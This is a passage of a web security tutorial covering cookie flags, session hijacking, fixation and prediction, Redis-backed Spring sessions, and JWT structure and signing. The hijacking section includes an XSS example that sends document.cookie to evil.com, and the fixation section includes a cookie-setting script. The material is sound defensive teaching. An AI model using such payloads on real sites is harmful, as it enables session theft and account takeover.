│  ├─────────────────────────────────────────────────────────────────┤   │
│  │                                                                 │   │
│  │  Controls when cookies are sent on cross-site requests          │   │
│  │                                                                 │   │
│  │  SameSite=Strict                                                │   │
│  │  • Cookie NEVER sent on cross-site requests                     │   │
│  │  • Even clicking link from email won't send cookie              │   │
│  │  • Best protection against CSRF                                 │   │
│  │  • May break some legitimate flows (links from other sites)     │   │
│  │                                                                 │   │
│  │  SameSite=Lax (DEFAULT in modern browsers)                      │   │
│  │  • Cookie sent on top-level navigation (clicking links)         │   │
│  │  • NOT sent on cross-site POST, iframe, AJAX                    │   │
│  │  • Good balance of security and usability                       │   │
│  │                                                                 │   │
│  │  SameSite=None                                                  │   │
│  │  • Cookie sent on ALL requests (including cross-site)           │   │
│  │  • MUST be combined with Secure flag                            │   │
│  │  • Only use if you NEED cross-site cookies (OAuth, embeds)      │   │
│  │                                                                 │   │
│  └─────────────────────────────────────────────────────────────────┘   │
│                                                                         │
│  ┌─────────────────────────────────────────────────────────────────┐   │
│  │  Path                                                           │   │
│  ├─────────────────────────────────────────────────────────────────┤   │
│  │                                                                 │   │
│  │  Restricts which paths receive the cookie                       │   │
│  │                                                                 │   │
│  │  Path=/admin  → Cookie only sent to /admin/*                    │   │
│  │  Path=/       → Cookie sent to all paths (most common)          │   │
│  │                                                                 │   │
│  │  NOTE: Path is NOT a security boundary!                         │   │
│  │  JavaScript on /public can still read cookies with Path=/admin  │   │
│  │  (unless HttpOnly is set)                                       │   │
│  │                                                                 │   │
│  └─────────────────────────────────────────────────────────────────┘   │
│                                                                         │
│  ┌─────────────────────────────────────────────────────────────────┐   │
│  │  Domain                                                         │   │
│  ├─────────────────────────────────────────────────────────────────┤   │
│  │                                                                 │   │
│  │  Controls which domains receive the cookie                      │   │
│  │                                                                 │   │
│  │  Set-Cookie from app.example.com:                               │   │
│  │                                                                 │   │
│  │  Domain=example.com                                             │   │
│  │  → Sent to: example.com, app.example.com, api.example.com       │   │
│  │                                                                 │   │
│  │  No Domain attribute (default)                                  │   │
│  │  → Sent to: app.example.com ONLY (most restrictive)             │   │
│  │                                                                 │   │
│  │  SECURITY: Omit Domain for most restrictive scope               │   │
│  │                                                                 │   │
│  └─────────────────────────────────────────────────────────────────┘   │
│                                                                         │
│  ┌─────────────────────────────────────────────────────────────────┐   │
│  │  Max-Age / Expires                                              │   │
│  ├─────────────────────────────────────────────────────────────────┤   │
│  │                                                                 │   │
│  │  Max-Age=3600      → Cookie expires in 1 hour                   │   │
│  │  Max-Age=0         → Delete cookie immediately                  │   │
│  │  Expires=<date>    → Cookie expires at specific date/time       │   │
│  │  Neither set       → Session cookie (deleted when browser closes)│   │
│  │                                                                 │   │
│  │  SECURITY:                                                      │   │
│  │  • Session cookies for sensitive apps (banking)                 │   │
│  │  • Short Max-Age for persistent sessions                        │   │
│  │  • Remember-me cookies need longer expiry (handle carefully)    │   │
│  │                                                                 │   │
│  └─────────────────────────────────────────────────────────────────┘   │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### The Perfect Session Cookie

```
Set-Cookie: JSESSIONID=<cryptographically-random-value>;
            Path=/;
            HttpOnly;
            Secure;
            SameSite=Lax;
            Max-Age=1800

Breaking it down:
- JSESSIONID=<random>  : Unpredictable session ID (128+ bits of entropy)
- Path=/               : Available to entire application
- HttpOnly             : JavaScript cannot read (XSS protection)
- Secure               : HTTPS only (network sniffing protection)
- SameSite=Lax         : Basic CSRF protection with usability
- Max-Age=1800         : 30 minutes (adjust per your needs)
```

---

## 3. SESSION ATTACKS

### Attack 1: Session Hijacking

```
┌─────────────────────────────────────────────────────────────────────────┐
│                      SESSION HIJACKING                                  │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  Attacker steals a valid session ID and uses it to impersonate user    │
│                                                                         │
│  ATTACK VECTORS:                                                        │
│                                                                         │
│  1. NETWORK SNIFFING (HTTP without TLS)                                │
│     ┌─────────┐      ┌─────────┐      ┌─────────┐                      │
│     │  User   │─────►│ Attacker│─────►│ Server  │                      │
│     └─────────┘ WiFi └─────────┘      └─────────┘                      │
│                  ↓                                                      │
│           Captures session cookie                                       │
│                                                                         │
│     PREVENTION: HTTPS everywhere + Secure cookie flag                   │
│                                                                         │
│  2. CROSS-SITE SCRIPTING (XSS)                                         │
│     <script>                                                            │
│       new Image().src = "https://evil.com/steal?c=" + document.cookie; │
│     </script>                                                           │
│                                                                         │
│     PREVENTION: HttpOnly cookie flag + XSS prevention                   │
│                                                                         │
│  3. MALWARE / BROWSER EXTENSION                                         │
│     Malicious software reads cookies from browser storage               │
│                                                                         │
│     PREVENTION: Limited (user's machine is compromised)                 │
│     MITIGATION: Session binding, short expiration, anomaly detection    │
│                                                                         │
│  4. PHYSICAL ACCESS                                                     │
│     Someone uses your unlocked computer                                 │
│                                                                         │
│     PREVENTION: Session timeout, re-auth for sensitive operations       │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Attack 2: Session Fixation

```
┌─────────────────────────────────────────────────────────────────────────┐
│                      SESSION FIXATION                                   │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  Attacker sets the session ID BEFORE victim logs in                     │
│                                                                         │
│  ATTACK FLOW:                                                           │
│                                                                         │
│  1. Attacker visits site, gets session ID: "evil123"                    │
│                                                                         │
│  2. Attacker sends victim a link:                                       │
│     https://bank.com/login?JSESSIONID=evil123                          │
│     or                                                                  │
│     <script>document.cookie="JSESSIONID=evil123";</script>             │
│                                                                         │
│  3. Victim clicks link, logs in successfully                            │
│     Server associates "evil123" with victim's account                   │
│                                                                         │
│  4. Attacker uses "evil123" (which they know!)                          │
│     Server thinks attacker is the victim!                               │
│                                                                         │
│  ┌─────────┐         ┌─────────┐         ┌─────────┐                   │
│  │ Attacker│         │  Victim │         │  Server │                   │
│  └────┬────┘         └────┬────┘         └────┬────┘                   │
│       │                   │                   │                         │
│       │──── Get session ─────────────────────►│                         │
│       │◄─── JSESSIONID=evil123 ──────────────│                         │
│       │                   │                   │                         │
│       │── Send evil123 ──►│                   │                         │
│       │   to victim       │                   │                         │
│       │                   │                   │                         │
│       │                   │── Login with ────►│                         │
│       │                   │   evil123         │                         │
│       │                   │◄─ Login success ──│                         │
│       │                   │                   │                         │
│       │─── Use evil123 ──────────────────────►│                         │
│       │◄── Welcome, Victim! (😱) ────────────│                         │
│                                                                         │
│  PREVENTION:                                                            │
│  • Generate NEW session ID after successful login                       │
│  • Never accept session IDs from URL parameters                         │
│  • Regenerate session ID on privilege level change                      │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Attack 3: Session Prediction

```
┌─────────────────────────────────────────────────────────────────────────┐
│                      SESSION PREDICTION                                 │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  Attacker guesses valid session IDs                                     │
│                                                                         │
│  VULNERABLE IMPLEMENTATIONS:                                            │
│                                                                         │
│  ❌ Sequential IDs:                                                     │
│     Session 1: 1001                                                     │
│     Session 2: 1002                                                     │
│     Session 3: 1003  ← Attacker tries 1004, 1005, 1006...              │
│                                                                         │
│  ❌ Timestamp-based:                                                    │
│     Session: 1642521600000  (Unix timestamp)                            │
│     Attacker knows approximate time → limited search space              │
│                                                                         │
│  ❌ Weak random:                                                        │
│     Using java.util.Random (predictable!)                               │
│     Attacker observes a few sessions → predicts next ones               │
│                                                                         │
│  ✅ SECURE:                                                             │
│     Session: "Kj7x9Lm2Qw4Rn8Yp1Tz6Vb3Hd5Fg0Jc"                         │
│     • 128+ bits of entropy                                              │
│     • Cryptographically secure random (SecureRandom)                    │
│     • No pattern, no predictability                                     │
│                                                                         │
│  MATH:                                                                  │
│  128-bit random ID = 2^128 possibilities                                │
│  = 340,282,366,920,938,463,463,374,607,431,768,211,456                 │
│  Even at 1 billion guesses/second = 10^22 years to brute force         │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Attack 4: Session Timeout Issues

```
┌─────────────────────────────────────────────────────────────────────────┐
│                      SESSION TIMEOUT VULNERABILITIES                    │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  TOO LONG TIMEOUT:                                                      │
│  • User logs into banking app at library                                │
│  • Walks away, forgets to logout                                        │
│  • Next person uses the still-active session                            │
│                                                                         │
│  NO ABSOLUTE TIMEOUT:                                                   │
│  • Session stays alive forever as long as there's activity              │
│  • Stolen session remains valid indefinitely                            │
│                                                                         │
│  BEST PRACTICE - TWO TIMEOUTS:                                          │
│                                                                         │
│  1. IDLE TIMEOUT (Inactivity):                                          │
│     If no activity for 15-30 minutes → session expires                  │
│     Reset timer on each request                                         │
│                                                                         │
│  2. ABSOLUTE TIMEOUT:                                                   │
│     Session expires after 8-24 hours regardless of activity             │
│     Forces re-authentication periodically                               │
│                                                                         │
│  SENSITIVE OPERATIONS:                                                  │
│  • Re-authenticate for: password change, payment, personal info         │
│  • Even with valid session, require recent authentication               │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```


## 5. DISTRIBUTED SESSIONS WITH REDIS

```
🔰 REDIS BASICS (Quick Refresher):
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
Redis = In-memory data store, extremely fast
Used for: Caching, sessions, pub/sub, rate limiting

Key concepts:
- Key-value store (like a HashMap)
- Data lives in memory (fast but volatile)
- Can persist to disk
- Supports TTL (time-to-live) - perfect for sessions!
```

### Why Distributed Sessions?
```
THE PROBLEM: Multiple Server Instances

┌─────────────────────────────────────────────────────────────────────────┐
│                                                                         │
│   WITHOUT DISTRIBUTED SESSIONS:                                         │
│                                                                         │
│   ┌──────────────┐                                                      │
│   │ Load Balancer│                                                      │
│   └──────┬───────┘                                                      │
│          │                                                              │
│   ┌──────┴──────┐                                                       │
│   │             │                                                       │
│   ▼             ▼                                                       │
│ ┌─────────┐  ┌─────────┐                                               │
│ │Server 1 │  │Server 2 │                                               │
│ │Session: │  │Session: │                                               │
│ │ abc123  │  │  (none) │                                               │
│ └─────────┘  └─────────┘                                               │
│                                                                         │
│   Request 1 → Server 1 → Session created                               │
│   Request 2 → Server 2 → "Who are you?!" 😕                            │
│                                                                         │
│   SOLUTIONS:                                                            │
│   1. Sticky sessions (load balancer always routes to same server)       │
│      ❌ Problem: Server dies = all sessions lost                        │
│                                                                         │
│   2. Distributed sessions (shared session store)                        │
│      ✅ Any server can handle any request                               │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘


WITH REDIS (Distributed Sessions):

┌─────────────────────────────────────────────────────────────────────────┐
│                                                                         │
│   ┌──────────────┐                                                      │
│   │ Load Balancer│                                                      │
│   └──────┬───────┘                                                      │
│          │                                                              │
│   ┌──────┴──────┐                                                       │
│   │             │                                                       │
│   ▼             ▼                                                       │
│ ┌─────────┐  ┌─────────┐                                               │
│ │Server 1 │  │Server 2 │                                               │
│ └────┬────┘  └────┬────┘                                               │
│      │            │                                                     │
│      └─────┬──────┘                                                     │
│            │                                                            │
│            ▼                                                            │
│      ┌──────────┐                                                       │
│      │  REDIS   │                                                       │
│      │ Session: │                                                       │
│      │  abc123  │                                                       │
│      └──────────┘                                                       │
│                                                                         │
│   Any server can read/write session from Redis ✅                       │
│   Server dies? No problem - session still in Redis                      │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
````

### Spring Session with Redis

```xml
<!-- pom.xml -->
<dependency>
    <groupId>org.springframework.session</groupId>
    <artifactId>spring-session-data-redis</artifactId>
</dependency>
<dependency>
    <groupId>org.springframework.boot</groupId>
    <artifactId>spring-boot-starter-data-redis</artifactId>
</dependency>
```

yaml

```yaml
# application.yml
spring:
  session:
    store-type: redis
    redis:
      namespace: myapp:sessions    # Prefix for Redis keys
      flush-mode: on_save          # When to write to Redis
  redis:
    host: ${REDIS_HOST:localhost}
    port: ${REDIS_PORT:6379}
    password: ${REDIS_PASSWORD:}
    ssl: true                      # Use TLS in production!
    timeout: 2000ms
    
server:
  servlet:
    session:
      timeout: 30m
```


```java
@Configuration
@EnableRedisHttpSession(maxInactiveIntervalInSeconds = 1800)  // 30 minutes
public class RedisSessionConfig {
    
    @Bean
    public LettuceConnectionFactory connectionFactory() {
        RedisStandaloneConfiguration config = new RedisStandaloneConfiguration();
        config.setHostName(redisHost);
        config.setPort(redisPort);
        config.setPassword(RedisPassword.of(redisPassword));
        
        LettuceClientConfiguration clientConfig = LettuceClientConfiguration.builder()
            .useSsl()  // Enable TLS
            .commandTimeout(Duration.ofMillis(2000))
            .build();
        
        return new LettuceConnectionFactory(config, clientConfig);
    }
    
    @Bean
    public RedisSerializer<Object> springSessionDefaultRedisSerializer() {
        // Use JSON serialization for debugging/portability
        return new GenericJackson2JsonRedisSerializer();
    }
    
    @Bean
    public CookieSerializer cookieSerializer() {
        DefaultCookieSerializer serializer = new DefaultCookieSerializer();
        serializer.setCookieName("SESSIONID");
        serializer.setDomainNamePattern("^.+?\\.(\\w+\\.[a-z]+)$");
        serializer.setCookiePath("/");
        serializer.setUseHttpOnlyCookie(true);
        serializer.setUseSecureCookie(true);
        serializer.setSameSite("Lax");
        return serializer;
    }
}
```

### What Redis Stores
```
Redis keys created by Spring Session:

KEY: myapp:sessions:sessions:abc123-def456-ghi789
TYPE: Hash

FIELD                          VALUE
─────────────────────────────────────────────────────────────────
sessionAttr:userId             123
sessionAttr:username           "deniz"
sessionAttr:roles              ["USER", "ADMIN"]
sessionAttr:loginTime          "2024-01-15T10:30:00Z"
sessionAttr:lastActivity       "2024-01-15T11:45:00Z"
creationTime                   1705312200000
maxInactiveInterval            1800
lastAccessedTime               1705316700000


Redis CLI commands to inspect:

# List all sessions
KEYS myapp:sessions:sessions:*

# View session data
HGETALL myapp:sessions:sessions:abc123-def456-ghi789

# Check TTL (time remaining)
TTL myapp:sessions:sessions:abc123-def456-ghi789

# Manually expire a session (logout from backend)
DEL myapp:sessions:sessions:abc123-def456-ghi789
````

### Session Security with Redis

```java
@Service
public class RedisSessionSecurityService {
    
    private final RedisTemplate<String, Object> redisTemplate;
    private final SessionRepository<? extends Session> sessionRepository;
    
    private static final String SESSION_KEY_PREFIX = "myapp:sessions:sessions:";
    
    /**
     * Invalidate all sessions for a user (password change, security concern)
     */
    public void invalidateAllUserSessions(Long userId) {
        // Find all sessions for this user
        // Note: This requires secondary index or scanning
        Set<String> keys = redisTemplate.keys(SESSION_KEY_PREFIX + "*");
        
        for (String key : keys) {
            Map<Object, Object> sessionData = redisTemplate.opsForHash().entries(key);
            Object sessionUserId = sessionData.get("sessionAttr:userId");
            
            if (userId.equals(sessionUserId)) {
                redisTemplate.delete(key);
                log.info("Invalidated session: {} for user: {}", key, userId);
            }
        }
    }
    
    /**
     * Count active sessions for a user
     */
    public int countUserSessions(Long userId) {
        int count = 0;
        Set<String> keys = redisTemplate.keys(SESSION_KEY_PREFIX + "*");
        
        for (String key : keys) {
            Object sessionUserId = redisTemplate.opsForHash()
                .get(key, "sessionAttr:userId");
            if (userId.equals(sessionUserId)) {
                count++;
            }
        }
        
        return count;
    }
    
    /**
     * Limit concurrent sessions per user
     */
    public void enforceSessionLimit(Long userId, int maxSessions) {
        // Get all user sessions with creation time
        List<SessionInfo> userSessions = new ArrayList<>();
        Set<String> keys = redisTemplate.keys(SESSION_KEY_PREFIX + "*");
        
        for (String key : keys) {
            Map<Object, Object> data = redisTemplate.opsForHash().entries(key);
            Object sessionUserId = data.get("sessionAttr:userId");
            
            if (userId.equals(sessionUserId)) {
                Long creationTime = (Long) data.get("creationTime");
                userSessions.add(new SessionInfo(key, creationTime));
            }
        }
        
        // If over limit, invalidate oldest sessions
        if (userSessions.size() > maxSessions) {
            userSessions.sort(Comparator.comparing(SessionInfo::creationTime));
            
            int toRemove = userSessions.size() - maxSessions;
            for (int i = 0; i < toRemove; i++) {
                redisTemplate.delete(userSessions.get(i).key());
                log.info("Removed excess session for user {}: {}", 
                         userId, userSessions.get(i).key());
            }
        }
    }
    
    record SessionInfo(String key, Long creationTime) {}
}
```

---

## 6. SESSIONS VS TOKENS - When to Use Which
```
┌─────────────────────────────────────────────────────────────────────────┐
│                    SESSIONS VS TOKENS (JWT)                             │
├───────────────────┬─────────────────────────┬───────────────────────────┤
│                   │       SESSIONS          │         TOKENS (JWT)      │
├───────────────────┼─────────────────────────┼───────────────────────────┤
│ State             │ Stateful (server stores)│ Stateless (self-contained)│
├───────────────────┼─────────────────────────┼───────────────────────────┤
│ Storage           │ Server (memory/Redis)   │ Client (cookie/storage)   │
├───────────────────┼─────────────────────────┼───────────────────────────┤
│ Scalability       │ Needs shared store      │ Any server can verify     │
├───────────────────┼─────────────────────────┼───────────────────────────┤
│ Revocation        │ Easy (delete from store)│ Hard (need blocklist)     │
├───────────────────┼─────────────────────────┼───────────────────────────┤
│ Size              │ Small (just ID)         │ Larger (contains claims)  │
├───────────────────┼─────────────────────────┼───────────────────────────┤
│ Server Memory     │ Uses memory per session │ No memory needed          │
├───────────────────┼─────────────────────────┼───────────────────────────┤
│ Best For          │ Traditional web apps    │ APIs, microservices, SPAs │
│                   │ Server-rendered pages   │ Mobile apps               │
│                   │ Need instant revocation │ Cross-domain auth         │
└───────────────────┴─────────────────────────┴───────────────────────────┘


DECISION TREE:

                    ┌──────────────────────────┐
                    │ What are you building?   │
                    └────────────┬─────────────┘
                                 │
              ┌──────────────────┼──────────────────┐
              │                  │                  │
              ▼                  ▼                  ▼
    ┌─────────────────┐  ┌─────────────────┐  ┌─────────────────┐
    │ Traditional     │  │ SPA + API       │  │ Microservices   │
    │ Server-rendered │  │                 │  │                 │
    │ Web App         │  │                 │  │                 │
    └────────┬────────┘  └────────┬────────┘  └────────┬────────┘
             │                    │                    │
             ▼                    ▼                    ▼
    ┌─────────────────┐  ┌─────────────────┐  ┌─────────────────┐
    │ ✅ SESSIONS     │  │ ✅ JWT + Refresh│  │ ✅ JWT          │
    │ (HttpOnly       │  │ (Access token   │  │ (Service-to-    │
    │  cookies)       │  │  short-lived)   │  │  service auth)  │
    └─────────────────┘  └─────────────────┘  └─────────────────┘


HYBRID APPROACH (Common pattern):

┌─────────────────────────────────────────────────────────────────────────┐
│                                                                         │
│  Browser ←──── Session Cookie ────► Backend-for-Frontend (BFF)         │
│                                              │                          │
│                                              │ JWT                      │
│                                              ▼                          │
│                                     Microservices / APIs                │
│                                                                         │
│  Best of both worlds:                                                   │
│  • HttpOnly session cookie for browser (secure, can't be stolen by XSS)│
│  • JWT for service-to-service (stateless, scalable)                    │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

---

## ✅ SECURITY CHECKLIST FOR SESSION 6
```
□ Session ID is cryptographically random (128+ bits entropy)
□ Session ID regenerated after login (prevent fixation)
□ Cookie flags set: HttpOnly, Secure, SameSite=Lax
□ Idle timeout configured (15-30 minutes for sensitive apps)
□ Absolute timeout configured (force re-auth after 8-24 hours)
□ Proper logout: invalidate session + clear cookie
□ Session binding considered (User-Agent, IP - with caution)
□ HTTPS everywhere (Secure cookie flag requires this)
□ Redis/distributed sessions for multi-server deployments
□ Redis connection uses TLS
□ Session data in Redis is minimal (no sensitive data if possible)
□ Rate limit session creation (prevent DoS)
```

---

## 🚫 COMMON MISTAKES
```
1. "We set HttpOnly, so XSS can't steal sessions"
   → HttpOnly prevents JS access, but XSS can still make requests WITH the cookie.
   → Still fix XSS vulnerabilities!

2. "Session ID in URL is fine for sharing links"
   → NEVER put session ID in URL. Gets logged, cached, shared, bookmarked.
   → Always use cookies for session IDs.

3. "We regenerate session ID periodically for security"
   → Regenerate on LOGIN and PRIVILEGE CHANGE, not randomly.
   → Random regeneration breaks legitimate users.

4. "Sticky sessions solve our distributed problem"
   → Sticky sessions fail when servers die.
   → Use proper distributed sessions (Redis).

5. "Redis is fast, we don't need TLS"
   → Sessions contain sensitive data. Always TLS, even for Redis.

6. "We store the entire user object in session"
   → Sessions should be small. Store ID, fetch user when needed.
   → Large sessions = memory issues + serialization overhead.

7. "Cookie with Max-Age=0 deletes it"
   → Correct! But also explicitly invalidate server-side session.
   → Client could ignore the cookie deletion.
```

---


##  SESSION 6 COMPLETE

**Key Takeaways:**
- HTTP is stateless; sessions add state via cookies
- Cookie security flags are CRITICAL: ``HttpOnly``, Secure, ``SameSite``
- Session fixation: ALWAYS regenerate session ID after login
- Session hijacking: Mitigate with HTTPS, ``HttpOnly``, short timeouts
- Distributed sessions (Redis) needed for multi-server deployments
- Sessions vs Tokens: Different tools for different problems


# TOKEN-BASED AUTHENTICATION - JWT MASTERY Stateless Authentication - The Modern API Standard

## 1. WHAT IS JWT AND WHY USE IT?

### The Stateless Authentication Problem

```
SESSION-BASED (Stateful):
┌─────────────────────────────────────────────────────────────────────────┐
│                                                                         │
│  Client sends: Cookie: SESSIONID=abc123                                 │
│                                                                         │
│  Server must:                                                           │
│  1. Look up "abc123" in session store (memory/Redis)                    │
│  2. Retrieve user data                                                  │
│  3. Verify not expired                                                  │                    
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

**PROBLEM: Every request needs database/cache lookup**                     
**PROBLEM: Session store becomes single point of failure**                 
**PROBLEM: Hard to scale across multiple services** 

```
TOKEN-BASED (Stateless):
┌─────────────────────────────────────────────────────────────────────────┐
│                                                                         │
│  Client sends: Authorization: Bearer eyJhbGciOiJIUzI1NiIs...            │
│                                                                         │
│  Server must:                                                           │
│  1. Verify signature (cryptographic operation, no DB)                   │
│  2. Check expiration (embedded in token)                                │
│  3. Read user data (embedded in token)                                  │
│                                                                         │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

**BENEFIT: No database lookup needed!**                                    
**BENEFIT: Any server can verify (just needs the key)**                    
**BENEFIT: Perfect for microservices**                                     
### When to Use JWT


✅ USE JWT FOR:
- ==**REST APIs consumed by SPAs or mobile apps**==
- ==**Microservices communication**==
- ==**Cross-domain authentication**==
- ==**When you need stateless scaling**==
- ==**OAuth 2.0 / OpenID Connect implementations==**

❌ DON'T USE JWT FOR:
- **Traditional server-rendered web apps (use sessions)**
- **When you need instant revocation (sessions are better)**
- **Storing sensitive data (JWTs can be decoded by anyone)**
- **When tokens would be very large (lots of claims)**


---

## 2. JWT STRUCTURE - The Three Parts

```
JWT = Header.Payload.Signature

eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkRlbml6IiwiaWF0IjoxNTE2MjM5MDIyfQ.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c
└──────────────┬───────────────┘.└────────────────────────────────┬─────────────────────────────────┘.└──────────────┬───────────────┘
            HEADER                                             PAYLOAD                                           SIGNATURE
         (algorithm)                                     (claims/data)                                    (verification)
```

### Part 1: Header

json

```json
{
  "alg": "HS256",    // Signing algorithm
  "typ": "JWT"       // Token type
}

Base64URL encoded: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9
```
```
COMMON ALGORITHMS:

┌─────────────┬────────────────────────────────────────────────────────────┐
│ Algorithm   │ Description                                                │
├─────────────┼────────────────────────────────────────────────────────────┤
│ HS256       │ HMAC + SHA-256 (symmetric - same key signs & verifies)     │
│ HS384       │ HMAC + SHA-384                                             │
│ HS512       │ HMAC + SHA-512                                             │
├─────────────┼────────────────────────────────────────────────────────────┤
│ RS256       │ RSA + SHA-256 (asymmetric - private signs, public verifies)│
│ RS384       │ RSA + SHA-384                                              │
│ RS512       │ RSA + SHA-512                                              │
├─────────────┼────────────────────────────────────────────────────────────┤
│ ES256       │ ECDSA + P-256 curve (asymmetric, smaller keys)             │
│ ES384       │ ECDSA + P-384 curve                                        │
│ ES512       │ ECDSA + P-521 curve                                        │
├─────────────┼────────────────────────────────────────────────────────────┤
│ none        │ ❌ NO SIGNATURE - NEVER USE!                               │
└─────────────┴────────────────────────────────────────────────────────────┘
````

### Part 2: Payload (Claims)


```json
{
  // REGISTERED CLAIMS (standardized, optional but recommended)
  "iss": "https://myapp.com",        // Issuer - who created the token
  "sub": "user123",                   // Subject - who the token is about
  "aud": "https://api.myapp.com",    // Audience - intended recipient
  "exp": 1735689600,                  // Expiration - Unix timestamp
  "nbf": 1735686000,                  // Not Before - token not valid before this
  "iat": 1735686000,                  // Issued At - when token was created
  "jti": "unique-token-id-xyz",       // JWT ID - unique identifier
  
  // PUBLIC CLAIMS (custom, registered in IANA registry)
  "name": "Deniz",
  "email": "deniz@example.com",
  
  // PRIVATE CLAIMS (custom, agreed between parties)
  "roles": ["USER", "ADMIN"],
  "permissions": ["read:orders", "write:orders"],
  "tenantId": "tenant-456"
}

Base64URL encoded: eyJzdWIiOiJ1c2VyMTIzIiwibmFtZSI6IkRlbml6Ii...
```
```
⚠️ CRITICAL: Payload is NOT encrypted!

Anyone can decode a JWT and read its contents:

$ echo "eyJzdWIiOiJ1c2VyMTIzIn0" | base64 -d
{"sub":"user123"}
```

**==NEVER put sensitive data in JWT:**==
==**❌ Passwords**==
==**❌ Credit card numbers**==
==**❌ Social security numbers**==
==**❌ API keys**==
==**❌ Secrets**==

==**The signature prevents MODIFICATION, not READING.==**

### Part 3: Signature
```
SIGNATURE CREATION:

┌─────────────────────────────────────────────────────────────────────────┐
│                                                                         │
│  HMAC-SHA256 (HS256):                                                   │
│                                                                         │
│  signature = HMACSHA256(                                                │
│      base64UrlEncode(header) + "." + base64UrlEncode(payload),         │
│      secret                                                             │
│  )                                                                      │
│                                                                         │
│  RSA-SHA256 (RS256):                                                    │
│                                                                         │
│  signature = RSASHA256(                                                 │
│      base64UrlEncode(header) + "." + base64UrlEncode(payload),         │
│      privateKey                                                         │
│  )                                                                      │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘


SIGNATURE VERIFICATION:

┌─────────────────────────────────────────────────────────────────────────┐
│                                                                         │
│  1. Split token: header.payload.signature                               │
│  2. Recompute signature from header.payload using key                   │
│  3. Compare with received signature                                     │
│                                                                         │
│  If match → Token is authentic and unmodified ✅                        │
│  If no match → Token was tampered or forged ❌                          │
│                                                                         │
│  THEN check claims:                                                     │
│  • exp: Is token expired?                                               │
│  • nbf: Is token valid yet?                                             │
│  • iss: Is issuer expected?                                             │
│  • aud: Is audience correct?                                            │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

---

## 3. SIGNING ALGORITHMS - HS256 vs RS256 vs ES256

### HS256 (Symmetric)
```
┌─────────────────────────────────────────────────────────────────────────┐
│                      HS256 (HMAC-SHA256)                                │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  SAME SECRET KEY for signing AND verifying                              │
│                                                                         │
│  ┌─────────────┐           ┌─────────────┐           ┌─────────────┐   │
│  │   AUTH      │           │   SECRET    │           │   API       │   │
│  │   SERVER    │           │    KEY      │           │   SERVER    │   │
│  │             │           │   🔑        │           │             │   │
│  │  Signs JWT  │◄─────────►│  (shared)   │◄─────────►│ Verifies JWT│   │
│  └─────────────┘           └─────────────┘           └─────────────┘   │
│                                                                         │
│  PROS:                                                                  │
│  • Simple to implement                                                  │
│  • Fast (symmetric crypto is faster)                                    │
│  • Smaller tokens                                                       │
│                                                                         │
│  CONS:                                                                  │
│  • Secret must be shared with ALL verifiers                            │
│  • If any verifier is compromised, attacker can forge tokens           │
│  • Hard to rotate keys (all services need update)                       │
│                                                                         │
│  USE WHEN:                                                              │
│  • Single service (auth + API in same app)                              │
│  • All services are trusted and tightly coupled                         │
│  • Simple setup is priority                                             │
│                                                                         │
│  SECRET KEY REQUIREMENTS:                                               │
│  • At least 256 bits (32 bytes) of entropy                              │
│  • Cryptographically random                                             │
│  • NOT a simple password like "mysecret"                                │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### RS256 (Asymmetric)
```
┌─────────────────────────────────────────────────────────────────────────┐
│                      RS256 (RSA-SHA256)                                 │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  PRIVATE KEY signs, PUBLIC KEY verifies                                 │
│                                                                         │
│  ┌─────────────┐                             ┌─────────────┐            │
│  │   AUTH      │                             │   API       │            │
│  │   SERVER    │                             │   SERVER    │            │
│  │             │                             │             │            │
│  │ Private Key │                             │ Public Key  │            │
│  │   🔐        │──── Signs JWT ────►         │   🔓        │            │
│  │   (secret)  │                             │   (shared)  │            │
│  └─────────────┘                             └─────────────┘            │
│                                                      │                  │
│                                              Can only VERIFY,           │
│                                              cannot FORGE               │
│                                                                         │
│  PROS:                                                                  │
│  • Only auth server needs private key                                   │
│  • Public key can be distributed freely                                 │
│  • Compromised API server can't forge tokens                            │
│  • Public keys can be published (JWKS endpoint)                         │
│  • Easy key rotation                                                    │
│                                                                         │
│  CONS:                                                                  │
│  • Slower than symmetric (RSA operations)                               │
│  • Larger key sizes (2048-4096 bits)                                    │
│  • More complex setup                                                   │
│                                                                         │
│  USE WHEN:                                                              │
│  • Microservices architecture                                           │
│  • Third parties need to verify tokens                                  │
│  • OAuth/OIDC implementation                                            │
│  • Different trust levels between services                              │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### ES256 (Elliptic Curve)
```
┌─────────────────────────────────────────────────────────────────────────┐
│                      ES256 (ECDSA P-256)                                │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  Like RS256 but with Elliptic Curve Cryptography                        │
│                                                                         │
│  COMPARISON:                                                            │
│  ┌──────────────┬─────────────────────────────────────────────────────┐│
│  │              │     RS256           │     ES256                     ││
│  ├──────────────┼─────────────────────┼───────────────────────────────┤│
│  │ Key Size     │ 2048-4096 bits      │ 256 bits                      ││
│  │ Signature    │ 256-512 bytes       │ 64 bytes                      ││
│  │ Speed Sign   │ Slower              │ Faster                        ││
│  │ Speed Verify │ Faster              │ Slightly slower               ││
│  │ Security     │ Equivalent          │ Equivalent (at 256 bits)      ││
│  └──────────────┴─────────────────────┴───────────────────────────────┘│
│                                                                         │
│  PROS:                                                                  │
